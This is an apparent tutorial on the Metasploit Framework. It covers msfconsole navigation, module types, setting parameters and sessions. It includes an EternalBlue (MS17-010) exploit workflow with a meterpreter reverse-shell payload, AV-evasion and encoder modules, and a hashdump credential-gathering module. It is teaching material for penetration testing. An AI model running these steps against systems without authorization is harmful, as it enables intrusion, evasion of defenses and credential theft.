# 🚀 1. Introduction to Metasploit Framework

## **🔹 Overview**
**Metasploit** is the most widely used **exploitation framework**. It is a **powerful tool** that supports **all phases of penetration testing**, from **information gathering** to **post-exploitation**. It is commonly used for **vulnerability research**, **exploit development**, and **penetration testing**.

## **🔹 Metasploit Versions**
Metasploit comes in two main versions:

| **Version** | **Description** |
|------------|----------------|
| **Metasploit Pro** | **Commercial** version with a **GUI**, used for **automated** testing and **team collaboration**. |
| **Metasploit Framework** | **Open-source** version that runs in the **command line**, used by most penetration testers. |

This guide will focus on **Metasploit Framework**, which is available on **AttackBox** and **Kali Linux**.

---

## **🔹 Main Components of Metasploit Framework**
Metasploit consists of several important **components**, each serving a different purpose.

### **1️⃣ msfconsole**
- **The main command-line interface** of Metasploit.
- Provides access to various **modules**, **tools**, and **exploitation features**.

### **2️⃣ Modules**
Metasploit uses **modules** to perform various tasks like **scanning**, **exploitation**, and **post-exploitation**.

| **Module Type** | **Description** |
|---------------|----------------|
| **Exploit** | Pre-built **exploits** targeting **vulnerabilities**. |
| **Payload** | Malicious code executed after **exploitation** (e.g., reverse shell, meterpreter). |
| **Auxiliary** | Modules for **scanning, enumeration, and brute-force attacks**. |
| **Post** | Modules for **post-exploitation activities** like privilege escalation. |
| **Encoder** | Obfuscates payloads to **evade detection**. |
| **NOP (No Operation)** | Used for **buffer overflow exploits** (beyond this module’s scope). |

### **3️⃣ Tools**
Metasploit includes **stand-alone tools** useful for **penetration testing**:

| **Tool** | **Function** |
|---------|-------------|
| **msfvenom** | Used to **generate payloads**. |
| **pattern_create** | Generates a unique pattern for **buffer overflow debugging**. |
| **pattern_offset** | Identifies the **offset in memory** for exploit development. |

---

## **🔹 What You Will Learn**
By the end of this module, you will:
✔ **Navigate Metasploit’s command-line interface.**  
✔ **Find and use relevant exploits.**  
✔ **Set module parameters correctly.**  
✔ **Exploit vulnerable services on a target system.**  

🔹 **Metasploit is an essential tool for penetration testing!** Let’s dive in and learn how to use it effectively. 🚀

---
# 🛠️ **2. Metasploit Framework: Modules and Key Concepts**

## **📌 Metasploit Console (msfconsole)**
The **Metasploit Console** (`msfconsole`) is the **primary interface** for interacting with Metasploit's modules. It allows you to:
- **Run exploits**
- **Perform scans**
- **Brute-force passwords**
- **Manage payloads**
- **Conduct post-exploitation tasks**

Launch the Metasploit console using:
```bash
msfconsole
````

---

## **📌 Key Concepts: Vulnerability, Exploit, and Payload**

|**Term**|**Description**|
|---|---|
|**Exploit**|Code that leverages a **vulnerability** on the target system.|
|**Vulnerability**|A **flaw** in design, coding, or logic that allows an attacker to compromise a system.|
|**Payload**|The actual **malicious code** that executes on the target once the exploit succeeds. (e.g., opening a shell, downloading malware, etc.)|

---

## **📌 Metasploit Module Types**

Metasploit organizes its functionalities into **modules**, each with a specific purpose:

### **1️⃣ Auxiliary Modules**

💡 **Supporting tools** like scanners, crawlers, and brute-force attacks.

```bash
use auxiliary/scanner/http/http_version
```

### **2️⃣ Encoders**

💡 **Obfuscates payloads** to bypass **signature-based** antivirus detection.

```bash
use encoder/x86/shikata_ga_nai
```

⚠ **Encoders alone don’t guarantee evasion**. Many AVs detect encoded payloads.

### **3️⃣ Evasion Modules**

💡 **Specifically designed to evade antivirus detection.**

```bash
use evasion/windows/meterpreter_inject
```

### **4️⃣ Exploit Modules**

💡 **Exploits known vulnerabilities** to gain access to target systems.

```bash
use exploit/windows/smb/ms17_010_eternalblue
```

### **5️⃣ NOP (No Operation)**

💡 Used for **buffer overflow exploits**, ensuring **consistent payload sizes**.

```bash
use nop/x86/nop
```

### **6️⃣ Payloads**

💡 **Malicious code executed after successful exploitation.**

- **Single (Inline) Payloads**: Self-contained.
- **Staged Payloads**: Download in parts for **smaller** initial footprint.

#### **🔹 Payload Naming Conventions**

|**Payload Type**|**Example**|**Description**|
|---|---|---|
|**Single (Inline)**|`windows/shell_reverse_tcp`|Everything sent at once.|
|**Staged**|`windows/x64/shell/reverse_tcp`|Uses **stager** to fetch payload later.|
|**Meterpreter**|`windows/meterpreter/reverse_tcp`|A more powerful interactive shell.|

```bash
set payload windows/x64/meterpreter/reverse_tcp
```

### **7️⃣ Post-Exploitation Modules**

💡 **Used after exploitation** to escalate privileges, collect data, or maintain access.

```bash
use post/windows/gather/hashdump
```

---

## **📌 Payload Categories**

Metasploit organizes payloads into **four categories**:

|**Category**|**Description**|
|---|---|
|**Adapters**|Converts single payloads into **different formats** (e.g., PowerShell).|
|**Singles**|Self-contained payloads (e.g., add user, open Notepad).|
|**Stagers**|Creates **initial connection** between the attacker & target.|
|**Stages**|Sent after **stagers**, allowing larger payloads.|

---

## **📌 Identifying Single vs. Staged Payloads**

- **Single Payload Example:** `generic/shell_reverse_tcp`
- **Staged Payload Example:** `windows/x64/shell/reverse_tcp`

**Notice the difference:**

- **Single payloads** use **`_`** (underscore).
- **Staged payloads** use **`/`** (slash).

---

## **📌 Summary**

✔ **Metasploit Console (`msfconsole`)** is your main interface.  
✔ **Modules** are used for scanning, exploiting, and post-exploitation.  
✔ **Encoders & evasion** help bypass security defenses.  
✔ **Exploits** leverage **vulnerabilities** to compromise targets.  
✔ **Payloads** determine **what happens after exploitation**.  
✔ **Post-exploitation** helps maintain access and gather intel.

🚀 **Next Step:** Learning how to find & run exploits inside Metasploit!

---
# 🛠️ **3. Metasploit Console (`msfconsole`) - Navigation and Usage**

## **🚀 Launching Metasploit Console**
To start Metasploit, run:
```bash
msfconsole
````

Once launched, the prompt changes from `$` to:

```bash
msf6 >
```

or

```bash
msf5 >
```

(depending on your Metasploit version).

---

## **📌 Using Basic Linux Commands**

Metasploit supports **many Linux commands**, such as:

```bash
ls       # List files in the current directory
pwd      # Show the current directory
ping -c1 8.8.8.8  # Send a single ping to Google's DNS
clear    # Clear the terminal screen
history  # Show command history
exit     # Exit Metasploit
```

However, **output redirection** (`>`, `>>`) is **not supported**.

---

## **📌 Getting Help in Metasploit**

To display the **general help menu**, use:

```bash
help
```

For help on a specific command:

```bash
help set
```

---

## **📌 Module Context in Metasploit**

Metasploit modules are **contextual**. If you set a variable inside a module (e.g., `RHOSTS`), it **will not carry over** when you switch modules.

Example:

```bash
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 192.168.1.100
show options
```

If you switch to another module (e.g., a port scanner), you **must reconfigure RHOSTS**.

To **leave a module’s context**, use:

```bash
back
```

---

## **📌 Searching for Modules**

The `search` command finds **exploits, auxiliary modules, and payloads** by:

- **CVE number**
- **Exploit name (e.g., eternalblue, heartbleed)**
- **Target system (e.g., Windows, Unix, SMB, etc.)**

### **🔹 Basic Search**

```bash
search eternalblue
```

### **🔹 Filtered Search**

|**Filter**|**Usage Example**|
|---|---|
|By **Type**|`search type:auxiliary`|
|By **Platform**|`search platform:windows`|
|By **CVE**|`search cve:2021-34527`|

To **use a module from the search results**, reference its **index number**:

```bash
use 0
```

instead of:

```bash
use exploit/windows/smb/ms17_010_eternalblue
```

---

## **📌 Checking Module Information**

To **view details** about an exploit:

```bash
info exploit/windows/smb/ms17_010_eternalblue
```

OR, if inside the module:

```bash
info
```

This command displays:

- **Exploit description**
- **Authors**
- **References (CVE, MSRC, etc.)**
- **Required settings (RHOSTS, RPORT, etc.)**
- **Targets**

---

## **📌 Module Rankings**

Metasploit **ranks exploits** based on reliability:

|**Rank**|**Description**|
|---|---|
|**Excellent**|**Highly reliable**, rarely crashes the target.|
|**Great**|**Reliable**, may require slight modification.|
|**Good**|**Works**, but success rate varies.|
|**Normal**|**Less reliable**, might crash the target.|
|**Average**|**Requires adjustments**, moderate success rate.|
|**Low**|**Unstable**, likely to fail or crash the target.|
|**Manual**|**Needs user interaction** to be successful.|

To **list all modules** of a specific type:

```bash
show exploits
show auxiliary
show payloads
```

To **list available options** for a selected module:

```bash
show options
```

---

## **📌 Selecting an Exploit**

Use an exploit module:

```bash
use exploit/windows/smb/ms17_010_eternalblue
```

The prompt changes to:

```bash
msf6 exploit(windows/smb/ms17_010_eternalblue) >
```

---

## **📌 Conclusion**

✔ **Metasploit Console (`msfconsole`)** supports standard Linux commands.  
✔ **Modules have context**, meaning settings do not persist when switching modules.  
✔ Use **`search`** to find exploits, auxiliary modules, and payloads.  
✔ Use **`info`** to learn more about a module.  
✔ Use **`show options`** to view required parameters.  
✔ Exploits are ranked **based on reliability**.

🚀 **Next Step:** Setting up and running exploits inside Metasploit!

---
# 🎯 **4. Using Metasploit Modules - Setting Parameters and Running Exploits**

## **🚀 Launching and Navigating the Metasploit Console**
1. Start Metasploit:
   ```bash
   msfconsole
```

2. Identify where you are in Metasploit:
    - **msf6 >** → Default prompt (No module selected)
    - **msf6 exploit(...) >** → Inside a module (exploit, auxiliary, etc.)
    - **meterpreter >** → Inside a **Meterpreter shell** (post-exploitation)
    - **shell >** → Command shell on the target machine

---

## **🔎 Checking Available Parameters**

Once inside a module, use:

```bash
show options
```

This displays **required** and **optional** parameters for the selected module.

Example:

```bash
use exploit/windows/smb/ms17_010_eternalblue
show options
```

---

## **⚙️ Setting Parameters in Metasploit**

### **1️⃣ Setting Parameters for the Current Module**

```bash
set PARAMETER_NAME VALUE
```

Example:

```bash
set RHOSTS 10.10.10.5
set LPORT 4444
```

Check the parameters after setting:

```bash
show options
```

### **2️⃣ Setting Global Parameters**

Global parameters persist across modules.

```bash
setg PARAMETER_NAME VALUE
```

Example:

```bash
setg RHOSTS 10.10.10.5
```

To remove a global setting:

```bash
unsetg RHOSTS
```

To clear **all** parameters:

```bash
unset all
```

---

## **📌 Frequently Used Parameters**

|**Parameter**|**Description**|
|---|---|
|**RHOSTS**|Target machine IP (can be a range)|
|**RPORT**|Remote port (e.g., 445 for SMB)|
|**LHOST**|Attacker's machine IP|
|**LPORT**|Attacker's listening port|
|**PAYLOAD**|Type of payload to use (e.g., reverse shell)|
|**SESSION**|ID of the active session to interact with|

---

## **🚀 Running Exploits**

### **1️⃣ Using the `exploit` Command**

```bash
exploit
```

or

```bash
run
```

Both commands **launch the selected module**.

### **2️⃣ Running Exploit and Backgrounding the Session**

To automatically send the session to the background:

```bash
exploit -z
```

### **3️⃣ Checking if the Target is Vulnerable**

Before running an exploit, some modules support:

```bash
check
```

This determines whether the target is vulnerable **without exploiting it**.

---

## **📌 Managing Sessions**

### **1️⃣ Viewing Active Sessions**

```bash
sessions
```

This lists all active sessions.

### **2️⃣ Interacting with a Session**

```bash
sessions -i <session_id>
```

Example:

```bash
sessions -i 1
```

### **3️⃣ Backgrounding a Session**

```bash
background
```

or press:

```
CTRL + Z
```

### **4️⃣ Disconnecting a Session**

```bash
sessions -k <session_id>
```

---

## **🛠️ Example Workflow - Exploiting MS17-010**

```bash
# Start Metasploit
msfconsole

# Search for the EternalBlue exploit
search ms17_010

# Use the selected exploit
use exploit/windows/smb/ms17_010_eternalblue

# Set the target IP
set RHOSTS 10.10.10.5

# Set the local IP
set LHOST 10.10.10.100

# Set the payload (reverse shell)
set PAYLOAD windows/meterpreter/reverse_tcp

# Run the exploit
exploit

# Interact with the session
sessions -i 1
```

---

## **✅ Summary**

✔ **Use `show options`** to check required parameters.  
✔ **Use `set` to configure module-specific settings** and `setg` for global values.  
✔ **Run exploits with `exploit` or `run`**, and use `check` to verify vulnerabilities.  
✔ **Manage active sessions** with `sessions -i`, `background`, and `CTRL+Z`.

🎯 **Next Step:** Post-exploitation and Meterpreter commands!

